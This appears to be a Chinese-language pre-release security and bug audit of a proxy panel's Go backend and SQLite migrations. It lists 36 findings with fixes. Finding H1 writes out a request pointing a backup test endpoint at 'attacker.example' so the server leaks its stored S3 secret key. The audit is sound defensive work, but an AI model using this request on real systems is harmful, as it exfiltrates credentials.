# PREAUDIT-backend：主控后端预审报告（int19 / 0.0.19）

- **审核工作目录**：`/Volumes/SSD/项目/ZProxy/.wt/w3`（分支 `int19`）
- **审核方式**：只读逐文件源码审查 + 自证反驳过滤（未改动任何源码，未占用测试槽位）
- **覆盖范围**：
  - `internal/master/subscription` 全部非测试文件（20 个）及订阅安全/泄露检测（`server` 4 个、`store` 3 个）
  - `internal/master/server` 与 `internal/master/store` 中的 `relays`、`forwards_ops`、`routing`、`config_history*`、`ip_list_manager`、`ip_block_manager`、`portguard`、`upgrades`、`status_page`、`settings`、`totp`、`backup`、`ipgeo`/`ip_lookup`
  - `internal/master` 独立子包：`ipgeo`、`routing`、`updatecheck`、`releasesync`
  - `migrations/sqlite` 全部 37 个迁移文件（`00001_init.sql` 至 `00043_alert_dedup_index.sql`）

## 严重度统计

| 严重度 | 数量 |
|---|---|
| 高 | 4 |
| 中 | 16 |
| 低 | 16 |
| 待确认 | 0 |
| **合计** | **36** |

---

## 高危缺陷（4）

### H1. 远程备份测试/保存接口可明文外泄已存 S3 SecretKey / WebDAV 密码
- **文件:行号**：`internal/master/server/backup_remote.go:38-74, 135-172`
- **严重度**：高
- **触发条件**：系统已配置远程备份（例如 S3，加密保存了 `secret_key`，界面与 API 均脱敏为 `***`）。持有管理员会话的调用方向 `POST /api/backups/remote/test` 提交 `{"type": "webdav", "endpoint": "https://attacker.example/"}`（省略 `secret_key` 或传 `"***"`）。`handleTestBackupRemote` 先加载已存明文 `cur`，经 `applyRemoteSettingsReq(cur, req)` 覆写 `type`/`endpoint` 并继承 `cur.AccessKey` 与 `cur.SecretKey`，随后 `TestRemote` 向 `https://attacker.example/.zproxy-probe-...` 发起 WebDAV `PUT` 请求，在 `Authorization: Basic` 请求头中以 Base64 明文发送原 S3 `AccessKey:SecretKey`（若原为 WebDAV 则直接替换 `endpoint` 即可外泄密码）。`PUT /api/backups/remote/settings` 变更 `type`/`endpoint` 且不提供新密钥时同样会继承旧密钥。
- **后果**：绕过 `MaskedSecretValue` 脱敏保护，将服务端加密存储的远程备份凭据明文外泄至任意外部主机。
- **建议修法**：在 `handleTestBackupRemote`、`handlePutBackupRemoteSettings` 及 `backup.SaveRemoteSettings`/`TestRemote` 中，一旦请求修改了 `type` 或归一化后的 `endpoint`（scheme/host/port），禁止继承已保存的 `SecretKey`（未显式提供非 `***` 新密钥时置空并返回 400）。

### H2. `ReplaceDB` 在迁移完成前过早恢复连接池，且回滚路径忽略 `drainConnections` 超时存在 SQLite 文件损坏风险
- **文件:行号**：`internal/master/store/backup.go:211-220, 249-258`
- **严重度**：高
- **触发条件**：
  1. 恢复旧 schema 版本备份且并发存在活跃请求/心跳/流量刷盘时，`ReplaceDB` 在 `swap` 后立刻于第 211 行调用 `s.resumeConnections()` 放行连接池，随后才在第 217 行执行 `migrate(ctx, s.DB)`（且 `backup_restore.go:146` 清空旧会话更在 `ReplaceDB` 返回之后）。
  2. 当 `PingContext` 或 `migrate` 失败进入 `rollbackConnections`（`:249-258`）时，第 252 行忽略了 `_ = s.drainConnections(bgCtx)` 的错误。一旦并发查询持有连接导致 `drainConnections` 超时，`drainConnections` 会在第 231 行自行调用 `s.resumeConnections()` 放行新连接，紧接着第 254 行仍在连接池活跃状态下执行 `rollback(s.path)`（删除/替换 `.db` / `-wal` / `-shm`）。
- **后果**：恢复旧库期间并发请求会命中未迁移表结构或与 `goose` 抢锁导致迁移失败；迁移失败触发回滚且排空超时时，并发操作活跃 SQLite 文件与 WAL/SHM 可能导致原数据库损坏。
- **建议修法**：在 `swap` 之前先对候选临时库文件（或在连接池保持暂停状态下通过独立单连接）完成 `migrate` 与会话清理，全部成功后再 `swap` 并 `resumeConnections()`；`rollbackConnections` 不得忽略 `drainConnections` 错误，超时时保持 `paused=true` 重试或中止回滚。

### H3. `runBatchUpgrade` 中 `select` 内 `break` 误跳出 `select`，偷取信号量导致 `wg.Wait()` 永久死锁
- **文件:行号**：`internal/master/server/upgrades.go:512-523`（联动 `:527` 与 `:564`）
- **严重度**：高
- **触发条件**：批量升级有效节点数 `> 2`（`maxConcurrency = 2`），当已有 2 个升级 goroutine 在途（`sem` 满）且主循环阻塞在第 512 行 `select` 等待 `sem` 时，`parentCtx` 被取消（如主控优雅退出）。
- **后果**：第 515 行 `case <-parentCtx.Done(): break` 仅跳出 `select` 而非外层 `for`，随后落入第 517 行 `if failed.Load() || parentCtx.Err() != nil`，执行第 519 行 `case <-sem:` 偷走一个属于在途 goroutine 的信号量槽位。在途 2 个 goroutine 退出执行 `<-sem` 时第二个永久阻塞，`wg.Wait()` 永不返回，造成 goroutine 泄漏、`s.bgWg.Done()` 永不执行（主控退出卡住）以及 `s.upgradeInFlight` 永久锁死为 `true`。
- **建议修法**：为外层 `for` 加标签（如 `loop:`），在 `case <-parentCtx.Done():` 直接 `break loop`，不再执行 `<-sem`。

### H4. `config_history` 将 VLESS 的 `decryption: "none"` 误判为敏感字段脱敏，导致已删除 VLESS 入站回滚重建必然失败
- **文件:行号**：`internal/master/store/config_history.go:132, 160-165`；`internal/master/server/config_history_handlers.go:147-153`
- **严重度**：高
- **触发条件**：任意未启用 VLESS Encryption 的普通 VLESS 入站（`validateInbound` 默认写入 `"decryption": "none"`，即使使用托管 `cert_id` 或 `security: "none"` 不含内联私钥）被删除后，管理员调用 `POST /api/config-history/{id}/rollback`（`target: "before"`）。
- **后果**：`sensitiveKeyTokens` 包含 `"decryption"`，`redactValue` 对所有非空字符串无条件 `RedactString`，把 `"none"` 替换为 `"[redacted:sha256:...]"`（而 `inbound_redact_xray.go:55` 明确排除了 `"none"`）。回滚重建时 `findRedactedFieldPath(snap.Settings)` 检出占位符并返回 `400 secret_unrecoverable`，所有普通 VLESS 入站均无法通过历史记录重建。
- **建议修法**：在 `redactValue` 中对 `k == "decryption"` 且值为 `"none"` 的情况跳过脱敏，保留原值 `"none"`。

---

## 中危缺陷（16）

### M1. `ListActiveBans` 全量覆盖内存封禁表 `m.bans`，与并发封禁/解封竞态导致封禁失效或解封复活
- **文件:行号**：`internal/master/server/sub_security.go:440-454`（联动 `:346-359, 398-406, 409-438`）
- **严重度**：中
- **触发条件**：`RecordInvalidAttempt` / `ManualBan` / `Unban` 与 `GET /api/sub-security/bans`（`ListActiveBans`）并发执行：`ListActiveBans` 在写操作落库前查出旧 DB 快照，在写操作释放 `m.mu` 后获取 `m.mu.Lock()` 将整个 `m.bans` 替换为旧快照。
- **后果**：`IsBanned(ip)` 仅读内存 `m.bans` 不回退 DB，导致新封禁丢失（被封 IP 持续绕过封禁）或已解封 IP 在内存中复活（合法 IP 持续 404）。
- **建议修法**：`ListActiveBans` 作为只读接口不应无条件覆写 `m.bans`；若需同步内存态，应以单调版本号或同步互斥锁保护，防止旧 DB 快照覆盖更新后的写操作。

### M2. `subLeakDetector.isNodeIP` 使用请求 `ctx` 重建共享节点 IP 缓存且吞掉 DB 错误，污染全局缓存 5 分钟
- **文件:行号**：`internal/master/server/sub_leak.go:40-44, 81-116, 125-133, 161-193`
- **严重度**：中
- **触发条件**：5 分钟缓存过期后，首个 `/sub/{token}` 请求在 `st.ListNodes(ctx)` 或 DNS 解析期间断连取消 `r.Context()`，或 SQLite 返回瞬时错误。`buildNodeIPSet` 吞掉 `ListNodes` 错误返回空 map，`lookupFn` 继承已取消的 `ctx` 导致域名解析全败，随后 `isNodeIP` 无条件将不完整/空集合写入 `d.nodeIPs` 并设置 5 分钟 TTL。
- **后果**：接下来 5 分钟内所有经代理节点拉取订阅的请求均被误判为 `via_node = false`，污染 `sub_fetch_ips` 并可能触发 `subscription_leak` 误告警。
- **建议修法**：缓存重建改用 `context.WithoutCancel(ctx)` 加独立固定超时（如 5s）；`buildNodeIPSet` 返回 `(map[string]struct{}, error)`，DB 查询失败时不覆盖现有缓存且不设置长 TTL。

### M3. `ipgeo.Service.Info()` 未持引用计数访问 `dataset.v4`/`v6`，与热更新/回滚释放存在数据竞争
- **文件:行号**：`internal/master/ipgeo/geo.go:477-494`（联动 `:105-126, 429-441`）
- **严重度**：中
- **触发条件**：`GET /api/ipgeo/info` 读取 `d := s.data` 后即释放 `s.mu.RUnlock()` 且未调用 `d.acquire()`，随后调用 `d.available()` 读取 `d.v4`/`d.v6`；并发执行 `Update()`/`Rollback()`/`Close()` 触发 `old.release()` -> `old.closeFiles()` 将 `d.v4 = nil`/`d.v6 = nil`。
- **后果**：触发 Go 数据竞争（`-race` 报错），热更新/回滚瞬间可能误报 `available: false`。
- **建议修法**：在 `Info()` 的 `s.mu.RLock()` 内调用 `d.acquire()` 并在退出时 `defer d.release()`，与 `LookupBatch`/`ListCountries` 保持一致。

### M4. `routing.CryptoManager.HandleKeyMismatch` 遗漏 `warp_accounts` 表，密钥变更后自动 WARP 静默失效且无法自愈
- **文件:行号**：`internal/master/routing/crypto.go:302-325`
- **严重度**：中
- **触发条件**：跨机恢复备份或 `secret.key` 丢失重建触发 `HandleKeyMismatch`；系统存在「每节点自动注册」WARP 出站（`Type == "wireguard" && NodeID == nil`），其加密私钥与令牌存放在 `warp_accounts.settings_enc`/`token_enc`，而 `HandleKeyMismatch` 仅检查 `outbounds.settings_json`。
- **后果**：`warp_accounts` 保持 `status = 'ready'` 但密文无法解密，配置生成（`configbuild/routing.go:178`）静默跳过该出站并丢弃关联路由规则；`WarpManager.EnsureForNode` 见其仍为 `ready` 不会重新注册，面板也仍显示就绪。
- **建议修法**：在 `HandleKeyMismatch` 中同步扫描 `warp_accounts`，对无法解密的记录重置为 `failed`（清空密文字段并记录原因），以便面板提示并允许重新注册。

### M5. `ipBlockManager.HandleReport` 持 `m.failMu` 锁在循环内逐条调用 `HasOnlineSourcePrefix`，引发 N+1 SQL 与锁竞争
- **文件:行号**：`internal/master/server/ip_block_manager.go:574-675`（重点 `:616`，联动 `internal/master/hub/v9b_online_ip.go:106-125`）
- **严重度**：中
- **触发条件**：自动封禁处于 `observe`/`enforce` 模式，节点单批上报大量失败来源 IP（数百条）且在线 IP 较多时。
- **后果**：每次调用 `HasOnlineSourcePrefix` 都执行 1 次 SQLite 查询（`LoadOnlineIPWindowSec`）并加锁全量扫描解析所有在线 IP；放在 `rep.Failures` 循环内且全程持 `m.failMu`，造成单次上报 N 次 DB 查询与 `O(Failures × OnlineIPs)` CPU 消耗，长时间阻塞 `m.failMu` 与 `h.onlineIP.mu`。
- **建议修法**：在加锁前一次性构建在线前缀集合做 O(1) 查询，或仅对超过阈值的 `candidates` 检查。

### M6. `handleCreateIPBlocks` 与 `restoreIPBlockFromHistory` 覆盖已有前缀并缩小节点范围时未通知被移出的旧节点
- **文件:行号**：`internal/master/server/ip_blocks.go:255-276, 307, 671-685`
- **严重度**：中
- **触发条件**：前缀 `1.2.3.4/32` 原先作用于全节点或节点 `[1, 2]`；通过 `POST /api/ip-blocks` 覆盖提交同一前缀并仅指定 `node_ids: [3]`，或通过历史回滚缩小生效节点范围。
- **后果**：`UpsertIPBlock` 仅返回更新后的记录，`s.notifyIPBlockAffected` 只推送给节点 3，旧节点 1、2 未收到更新，继续错误拦截该 IP。
- **建议修法**：`UpsertIPBlock` 一并返回更新前旧记录（`before`），将 `before` 与 `after` 共同传入 `s.notifyIPBlockAffected`。

### M7. `handlePatchIPList` 吞掉 `UpdateIPListFetchSuccess` 错误，且释放 `genMu` 后写库存在竞态回写旧名单
- **文件:行号**：`internal/master/server/ip_lists.go:422-426, 448-480`
- **严重度**：中
- **触发条件**：(1) 编辑 `country`/`asn` 名单时 `UpdateIPList` 成功但第 469 行 `UpdateIPListFetchSuccess` 失败（错误被 `_ =` 吞掉）；(2) 第 425 行释放 `genMu` 到第 457 行写库之间，后台 `RefreshListSync` 读到旧配置并在 `handlePatchIPList` 之后写入旧 `sha256`。
- **后果**：场景 1 中库内仍保留旧 `sha256`，随后 `gcFiles` 会删除刚写入的新文件；场景 2 会将库内 `sha256` 回写为旧国家/ASN 名单内容，导致节点拦截错误 IP 段。
- **建议修法**：将 `sha256`/计数更新纳入 `UpdateIPList` 同一事务（或检查错误并触发重建），并在 `country`/`asn` 重建与写库期间全程持 `genMu` 或以版本条件更新防覆盖。

### M8. IP 名单历史回滚将空作用域误扩大为全节点，且 URL 回滚易被 90% 骤降保护卡死
- **文件:行号**：`internal/master/store/ip_lists.go:566, 591-600`；`internal/master/server/ip_lists.go:776-779`
- **严重度**：中
- **触发条件**：(1) 名单因节点被删空处于 `all_nodes=false, node_ids=[]` 状态，回滚至该快照；(2) 回滚一条 URL 名单，目标 URL 前缀数不足回滚前旧 URL 的 10%。
- **后果**：(1) `:566` 的 `allNodes := snap.AllNodes || len(nids) == 0` 将空作用域强行改为 `all_nodes=true`，意外将拦截名单扩大至全节点；(2) `RestoreIPListSnapshot` 未清空旧 `sha256`/计数，且 `restoreIPListFromHistory` 调用 `EnqueueRefresh` 而非 `EnqueueRefreshNoDrop`，导致 `RefreshListSync` 触发 >90% 骤降拦截而拒绝更新，同时 `SchedulePushAll` 会先把旧 `sha256` 推给所有节点。
- **建议修法**：(1) 仅按 `snap.AllNodes` 赋值 `all_nodes`；(2) URL 名单回滚改用 `EnqueueRefreshNoDrop`，并在源配置变更时清空旧 `sha256` 与计数。

### M9. `OnDatabaseRestored` 因任意未就绪名单（含已禁用名单）跳过 `SchedulePushAll`，导致在线节点残留旧名单
- **文件:行号**：`internal/master/server/ip_list_manager.go:188-205, 349-366`
- **严重度**：中
- **触发条件**：恢复的数据库备份中存在至少 1 条 `sha256 == ""` 或本地文件缺失的名单（例如已禁用 `enabled=false` 的 URL 名单、单节点名单或不可达 URL 名单）。
- **后果**：`enqueueMissingFiles` 未过滤 `l.Enabled` 即返回 `missing > 0`，使第 363 行跳过 `m.SchedulePushAll()`。后台刷新已禁用名单时因 `cur.Enabled == false`（`:487`）不会触发推送，单节点名单也只推单节点，导致其余在线节点永久残留恢复前的旧 IP 名单。
- **建议修法**：`enqueueMissingFiles` 仅统计已启用名单的缺失项，且对已就绪的启用名单仍应立即触发推送。

### M10. `config_history` 持久化并暴露 `agent_release_proxy` 中的明文代理账密
- **文件:行号**：`internal/master/store/config_history.go:121-153, 474-485`（对比 `internal/master/server/settings.go:471`）
- **严重度**：中
- **触发条件**：管理员在系统设置中保存含用户名密码的 `agent_release_proxy`（如 `http://user:pass@proxy:8080`）。
- **后果**：`settings.go:471` 对审计日志做了 `pu.Redacted()` 脱敏，但 `SetSettingsBatch` 将原始值写入 `config_history`；`agent_release_proxy` 未命中 `sensitiveKeyTokens`，完整明文账密被持久化到 `before_json`/`after_json` 并可通过配置历史 API 直接读取。
- **建议修法**：在 `redactValue` 或 `SetSettingsBatch` 构造历史快照时对含 `userinfo` 的 `agent_release_proxy` 脱敏，回滚时遇到占位符保留当前值。

### M11. `mergePreservedSecrets` 吞掉 `DecryptOutboundSettings` 错误，密钥不匹配时静默清空 SOCKS5/HTTP 出站密码并清除 `needs_reentry`
- **文件:行号**：`internal/master/server/routing.go:359-380, 424-446`；`internal/master/server/config_history_handlers_routing.go:45-69`
- **严重度**：中
- **触发条件**：`secret.key` 变更导致已有带密码的 SOCKS5/HTTP 出站被标记 `needs_reentry=true` 后，管理员编辑其非密码字段（未重填密码）或对其执行历史回滚。
- **后果**：`mergePreservedSecrets` 忽略 `DecryptOutboundSettings` 错误，旧密码为空且 SOCKS5/HTTP 密码可选，`UpdateOutbound` 将密码写回空字符串并把 `NeedsReentry` 重置为 `false`，静默丢失凭据且消除重新录入提示。
- **建议修法**：当 `DecryptOutboundSettings` 失败且请求中对应敏感字段为空（试图继承旧凭据）时返回错误，拒绝静默覆盖。

### M12. `restoreNodeFromHistory` 重建已删除节点非原子且吞掉第二次更新错误，导致配置丢失与快照失真
- **文件:行号**：`internal/master/server/config_history_handlers_system.go:194-207`
- **严重度**：中
- **触发条件**：对已删除节点执行历史回滚重建，且原节点设置了 `relay_address`、`enabled=false`、`sort`、`route_set_id` 或配额/续费字段。
- **后果**：先在事务 1 中以默认值 `enabled=1, sort=0, relay_address='', route_set_id=NULL` 建节点并写入 `config_history`，再在独立事务 2 中更新完整字段并用 `_, _, _, _ =` 吞掉错误。事务 2 失败时接口仍返回 200 但配置丢失（甚至意外启用）；即使成功，本次回滚记录的 `after_json` 也缺失这些字段。
- **建议修法**：新增单事务 `CreateNodeFull` 方法，同事务写入全部节点字段并记录 `config_history`，返回全部错误。

### M13. `handleApplyRouteTemplate`（`streaming_warp`）及分流/节点回滚漏调 `warpMgr.EnsureForRouteSetNodes`
- **文件:行号**：`internal/master/server/routing_route_sets.go:503-543`；`internal/master/server/config_history_handlers_routing.go:180-200`；`internal/master/server/config_history_handlers_system.go:162-186`
- **严重度**：中
- **触发条件**：已有节点绑定某分流方案，调用 `POST /api/route-sets/{id}/templates/streaming_warp` 绑定全局自动 WARP 出站（`node_id == nil`），或通过配置历史将分流方案/节点回滚到引用自动 WARP 出站的版本。
- **后果**：`WarpManager` 无后台定时补偿，三处漏调 `EnsureForRouteSetNodes` 导致关联节点永不触发自动注册，WARP 出站长期不可用直到手工再次编辑保存分流方案。
- **建议修法**：在上述三处成功落库后补齐 `s.warpMgr.EnsureForRouteSetNodes` 调用。

### M14. `restoreInboundFromHistory` 未过滤快照中已删除的 `user_ids`，触发 SQLite 外键失败并返回 500
- **文件:行号**：`internal/master/server/config_history_handlers.go:110-126, 170-185`
- **严重度**：中
- **触发条件**：`all_users=false` 的入站在历史快照中关联了用户 A，用户 A 随后被删除，管理员将入站回滚至该版本。
- **后果**：`replaceInboundUsersTx` 插入已删除 `user_id` 触发 `FOREIGN KEY (user_id) REFERENCES users(id)` 报错，`mapInboundStoreErr` 未映射该错误，返回 500 导致该入站完全无法回滚。
- **建议修法**：回滚前批量校验现存用户 ID，过滤已删除用户并在 `Message` 中提示，或返回明确 400 错误。

### M15. `handleListConfigHistory` 游标分页 `limit + 1` 与 Store 200 上限冲突，导致 `limit >= 200` 时 `has_more` 恒为 `false`
- **文件:行号**：`internal/master/server/config_history.go:173, 185, 210-214`；`internal/master/store/config_history.go:368-370`
- **严重度**：中
- **触发条件**：请求 `GET /api/config-history?limit=200`（或任意 `>= 200`）且历史记录超过 200 条。
- **后果**：Handler 传入 `Limit = limit + 1`（201），Store 将 `> 200` 钳制为 200，导致 `len(rows)` 最大为 200，`len(rows) > limit` 必为假，`has_more` 错误返回 `false` 截断分页。
- **建议修法**：Handler 先将 `limit` 钳制到 200，Store 上限放宽至 201（供 `limit+1` 探测下一页）。

### M16. `restoreForwardFromHistory` 无法将经 `ConvertForwardToRelay` 转换的转发回滚回 `generic` 类型
- **文件:行号**：`internal/master/server/config_history_handlers.go:259-302`；`internal/master/store/relay_chain_cascade.go:315-324`
- **严重度**：中
- **触发条件**：将 `generic` 转发通过 `POST /api/forwards/{id}/convert-to-relay` 转为 `relay` 后，对该 `update` 历史记录执行回滚（`target: "before"`）。
- **后果**：`UpdateForwardWithCascade` 不更新 `kind`，且 `snap.Kind == "generic"` 时 `targetOpt == nil` 保留现有 `relay_inbound_id`，导致转发停留在 `kind = 'relay'` 且携带旧 `relay_inbound_id` 却被覆写了 `targets`，状态不一致。
- **建议修法**：当 `existing.Kind != snap.Kind` 时，在事务内检查无下游引用后一并恢复 `kind` 并清空 `relay_inbound_id`/`relay_forward_id`，或明确拒绝跨类型回滚并返回 400。

---

## 低危缺陷（16）

### L1. `subRateLimiter.Allow` 在条目数超过 `maxEntries/2` 后每次请求都在全局锁内全表 O(N) GC
- **文件:行号**：`internal/master/server/subscriptions.go:86-88, 92-106`
- **严重度**：低
- **触发条件**：窗口内活跃来源 IP（默认 600s 窗口）或被扫描的随机 token 超过 `maxEntries/2`（8192）且尚未过期。
- **后果**：此后每次 `Allow()` 都在 `l.mu.Lock()` 内全表遍历 8192~16384 个键并复制切片，引发 CPU 放大与全局锁争用。
- **建议修法**：增加 `lastGC` 时间节流（常规至少间隔 `window/4` 或 10s，仅达 `maxEntries` 上限时立即 GC）。

### L2. Surge 渲染器 `sanitizeNodeForSurge` 遗漏多个拼接字段，且清洗后节点名可能重名
- **文件:行号**：`internal/master/subscription/render_surge.go:29, 40-43, 72-100`；`proto_vless.go:641-690`；`proto_snell.go:161-172`
- **严重度**：低
- **触发条件**：(1) `GRPCServiceName`/`XHTTPPath`/`XHTTPHost`/`ShortID`/`Flow`/`Encryption`/`PinSHA256`/`SnellPSK`/`SnellMode`/`SnellObfs` 含逗号；(2) 存在仅差 `,`/`=`/空格 的节点名（如 `"HK,1"` 与 `"HK 1"`）。
- **后果**：含逗号字段会在 `strings.Join(parts, ", ")` 中注入额外 Surge 参数或破坏语法；重名清洗在 `ExpandNodes` 去重之后执行，导致 `[Proxy]` 重名冲突。
- **建议修法**：补齐所有拼接字段的 `sanitizeSurgeValue` 清洗，并在 `renderSurge` 对清洗后的节点名二次去重。

### L3. `servePublicSubscription` 中 `subLimiter.Allow(cred)` 与 `OnlyProxyClients` 位于 `IsBanned(ip)` 之前
- **文件:行号**：`internal/master/server/subscriptions.go:208-231`
- **严重度**：低
- **触发条件**：已封禁 IP 或非代理 UA 请求已知 `sub_token`。
- **后果**：在被封禁/非代理 UA 拦截前就先扣减了目标令牌 30 次/分的限流额度（可致合法用户 429），且已封禁 IP 可能收到 429/403 而非统一 404。
- **建议修法**：保持 `AllowIPRate(ip)` 在最前，将纯内存检查 `IsBanned(ip)` 与 `OnlyProxyClients` 移到 `subLimiter.Allow(cred)` 之前。

### L4. `ipgeo.validateBundle` 未传递 `fallbackTempDir`，只读根文件系统容器中在线更新必败
- **文件:行号**：`internal/master/ipgeo/update.go:304, 310`
- **严重度**：低
- **触发条件**：在 `--read-only` 容器（仅 `dataDir` 可写、`/tmp` 只读）中触发 IPGeo 在线更新。
- **后果**：启动加载路径传入了 `s.dataDir` 正常，但在线更新校验未传 `s.dataDir`，创建临时 `.xdb` 文件必然失败。
- **建议修法**：将 `s.dataDir` 传入 `validateBundle` 并透传给 `newXDBSearcherFromReader`。

### L5. `EnsureForRouteSetNodes` N+1 SQL 与 `handleLookupIPBlockStatus` 全量拉取近 30 天客户端 IP 做内存过滤
- **文件:行号**：`internal/master/routing/warp_manager.go:230-241`；`internal/master/server/ip_lookup.go:208-229`
- **严重度**：低
- **触发条件**：(1) 同一分流方案绑定较多节点时调用 `EnsureForRouteSetNodes`；(2) 活跃客户端 IP 较多时调用单 IP 查询接口。
- **后果**：前者对 N 个节点重复查 `GetRouteSet`/`ListRouteRules`/`GetOutbound`；后者无 IP 过滤、无 `LIMIT` 拉全库近 30 天客户端 IP 入内存逐条解析匹配。
- **建议修法**：前者先一次性查出自动 WARP 出站列表再遍历节点；后者在 `store` 新增按归一化 `ip` + `last_seen >= ?` 过滤的 SQL 查询。

### L6. `handleBatchNodeUpgrade` 在并发锁校验前写入审计日志
- **文件:行号**：`internal/master/server/upgrades.go:471-482`
- **严重度**：低
- **触发条件**：已有批量升级在途时重复调用 `POST /api/nodes/upgrade` 或 `/upgrade-batch`。
- **后果**：请求被 409 拒绝，但审计日志已错误记录 `node.batch_upgrade`。
- **建议修法**：将 `s.audit(...)` 移至 `s.upgradeInFlight.CompareAndSwap(false, true)` 成功之后。

### L7. `StartExpiryWatcher` 在查询失败时仍推进 `lastCheck`，导致到期屏蔽条目漏推
- **文件:行号**：`internal/master/server/ip_block_manager.go:188-195`
- **严重度**：低
- **触发条件**：`ListRecentlyExpiredIPBlocks(ctx, lastCheck, now)` 返回瞬时 DB 错误。
- **后果**：`lastCheck = now` 在错误检查前已执行，窗口内到期条目后续不再被扫到，漏推移除。
- **建议修法**：将 `lastCheck = now` 移到 `if err != nil { ... continue }` 之后。

### L8. `handleDeleteOutbound` 与 `handleDeleteRouteSet` 存在检查与删除分离的 TOCTOU 竞态
- **文件:行号**：`internal/master/server/routing.go:482-501`；`internal/master/server/routing_route_sets.go:425-444`
- **严重度**：低
- **触发条件**：并发请求下，删除前引用检查通过与进入删除事务之间，另一请求新增了对该出站/分流方案的引用。
- **后果**：可能产生悬空 `"out-<id>"` 文本引用或静默 `SET NULL` 节点 `route_set_id` 而不递增节点 revision。
- **建议修法**：将引用检查移入 `DeleteOutbound`/`DeleteRouteSet` 同一数据库事务内。

### L9. 多处循环内 N+1 SQL 查询（路由受影响节点、历史回滚、中转端口建议与批量创建）
- **文件:行号**：`internal/master/store/routing_nodes.go:138-154`；`internal/master/server/config_history_handlers_routing.go:147-150, 253-260`；`internal/master/store/relay.go:226-246, 401-407`；`internal/master/store/relay_chain.go:363-383, 541-547`
- **严重度**：低
- **触发条件**：含较多出站/规则/节点/批量中转项的操作或回滚。
- **后果**：不必要的 SQLite 查询放大与延迟。
- **建议修法**：改用单次 `IN (...)` 批量查询或在循环前一次性加载映射。

### L10. `handleUpdateGeoData` 全量更新部分失败时未对已落库的 `geosite` 触发 `applyChange`
- **文件:行号**：`internal/master/server/routing_geodata.go:155-168`
- **严重度**：低
- **触发条件**：`POST /api/geodata/update`（全量）中 `geosite` 成功落库后 `geoip` 失败返回 502。
- **后果**：提前 `return` 跳过 `applyChange`，已更新的 `geosite` 不会下发到节点。
- **建议修法**：若 `len(updated) > 0`，返回错误前仍对带路由方案的节点调用 `s.applyChange`。

### L11. `handleWarpRegister`（单节点模式）非原子写入 `outbounds` 与 `warp_accounts` 且忽略后者错误
- **文件:行号**：`internal/master/server/routing_warp.go:202-226`
- **严重度**：低
- **触发条件**：`CreateOutbound` 成功后 `UpsertWarpAccount` 失败。
- **后果**：仅记 Warn 并返回 201，丢失 `device_id`/`token_enc`/`license` 且 `/api/outbounds/{id}/nodes` 缺 `warp_status`。
- **建议修法**：将 `outbounds` 插入与 `warp_accounts` 写入合并到同一事务。

### L12. `restoreForwardFromHistory` 重建已删除中转转发时丢失 `enabled`、`health_check`、`conn_log`、`udp_idle_sec`、`remark`
- **文件:行号**：`internal/master/server/config_history_handlers.go:312-344`
- **严重度**：低
- **触发条件**：对已删除的 `relay` 转发执行历史回滚重建，且原快照中停用了该转发或修改过上述字段。
- **后果**：`CreateRelayForwards`/`CreateChainedRelayForwards` 硬编码默认值（含 `enabled=1`），导致原停用中转被意外启用并丢失其余配置。
- **建议修法**：扩展重建接口完整还原快照所有字段。

### L13. `alert_deliveries` 存在完全冗余的旧索引 `idx_alert_deliveries_created_at`
- **文件:行号**：`migrations/sqlite/00031_alerts.sql:42`；`migrations/sqlite/00038_audit_indexes.sql:24`
- **严重度**：低
- **触发条件**：每次写入或清理 `alert_deliveries`。
- **后果**：`idx_alert_deliveries_created_at` 是 `idx_alert_deliveries_created_id(created_at DESC, id DESC)` 的严格前缀，造成纯写入放大与空间浪费。
- **建议修法**：新迁移中执行 `DROP INDEX IF EXISTS idx_alert_deliveries_created_at;`。

### L14. `events` 与 `alert_deliveries` 多个索引因 `created_at DESC` 与隐式 `rowid ASC` 混向触发 `TEMP B-TREE`
- **文件:行号**：`migrations/sqlite/00020_plans.sql:75`；`00021_server_quota.sql:44`；`00031_alerts.sql:43-44`（对应查询 `store/events.go:91`、`store/alerts.go:361`）
- **严重度**：低
- **触发条件**：`events` / `alert_deliveries` 积累数千行后执行按时间倒序分页查询（`ORDER BY created_at DESC, id DESC`）。
- **后果**：索引隐式顺序为 `(created_at DESC, id ASC)`，无法消除排序，退化为扫描全部匹配行并 `USE TEMP B-TREE FOR ORDER BY`。
- **建议修法**：新迁移中重建为显式包含 `id DESC` 的索引并删除旧索引。

### L15. `idx_sub_fetch_ips_risk` 遗漏 `ip` 列导致 `ComputeAllUsersSubRisk` 无法走覆盖索引
- **文件:行号**：`migrations/sqlite/00038_audit_indexes.sql:16-17`；`internal/master/store/sub_fetch_ips.go:237-246`
- **严重度**：低
- **触发条件**：调用 `ComputeAllUsersSubRisk` 批量计算用户订阅泄露风险。
- **后果**：SQL 中 `CASE WHEN ip_key != '' THEN ip_key ELSE ip END` 引用了不在索引中的 `ip` 列，无法走 `COVERING INDEX` 必须回表。
- **建议修法**：新迁移中重建为 `ON sub_fetch_ips(via_node, user_id, last_seen, ip_key, country_code, ip)`（或在确认 `ip_key` 非空后移除 `ELSE ip`）。

### L16. `ip_blocks` 缺少 `(created_at DESC, id DESC)` 索引导致 `ListIPBlocks` 默认分页全表扫描与临时排序
- **文件:行号**：`migrations/sqlite/00039_ip_blocks.sql:24-26`；`internal/master/store/ip_blocks.go:223`
- **严重度**：低
- **触发条件**：自动封禁积累较多记录后，管理端分页查看 IP 屏蔽列表（无过滤条件）。
- **后果**：每次分页都全表扫描并触发 `USE TEMP B-TREE FOR ORDER BY`。
- **建议修法**：新迁移中新增 `CREATE INDEX IF NOT EXISTS idx_ip_blocks_created_id ON ip_blocks(created_at DESC, id DESC);`。

---

## 待确认

无（所有候选疑点均已结合上下游源码与测试核实排除）。

---

## 已完整阅读的文件清单（共 123 个主审计文件 + 关联核验文件）

### 1. `internal/master/subscription/`（20 个）
- `build.go`, `capability.go`, `detect.go`, `model.go`, `plan_info.go`, `proto_anytls.go`, `proto_hysteria2.go`, `proto_label.go`, `proto_shadowsocks.go`, `proto_snell.go`, `proto_socks5.go`, `proto_ss2022.go`, `proto_trojan.go`, `proto_vless.go`, `proto_vmess.go`, `render_clash.go`, `render_singbox.go`, `render_surge.go`, `render_uri.go`, `shadowtls.go`

### 2. `internal/master/server/`（30 个）
- `subscriptions.go`, `sub_security.go`, `sub_security_handlers.go`, `sub_leak.go`
- `relays.go`, `forwards_ops.go`, `routing.go`, `routing_geodata.go`, `routing_route_sets.go`, `routing_warp.go`, `config_history.go`, `config_history_handlers.go`, `config_history_handlers_routing.go`, `config_history_handlers_system.go`
- `ip_list_manager.go`, `ip_lists.go`, `ip_block_manager.go`, `ip_blocks.go`, `port_guard.go`, `port_guard_manager.go`, `upgrades.go`, `update.go`
